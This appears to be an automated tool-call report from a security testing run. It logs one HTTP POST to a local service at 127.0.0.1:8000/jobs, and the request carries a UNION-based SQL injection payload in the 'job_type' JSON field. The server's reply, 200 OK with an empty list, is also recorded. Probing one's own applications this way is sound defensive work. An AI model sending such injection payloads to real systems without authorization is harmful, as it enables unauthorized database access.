# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: double_quote_union_3cols_char
- **Call ID**: 3EQczj84zME4cjbkY2CZ4IibHMj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" UNION SELECT CHAR(97),CHAR(98),CHAR(99) -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (288 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 62

{"job_type": "\" UNION SELECT CHAR(97),CHAR(98),CHAR(99) -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 163ns, connect: 162.508µs, server: 1.790008ms, total: 2.127353ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:288] saved to /home/djx/yakit-projects/temp/http-request-3050298607.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1774363993.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:14:57 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
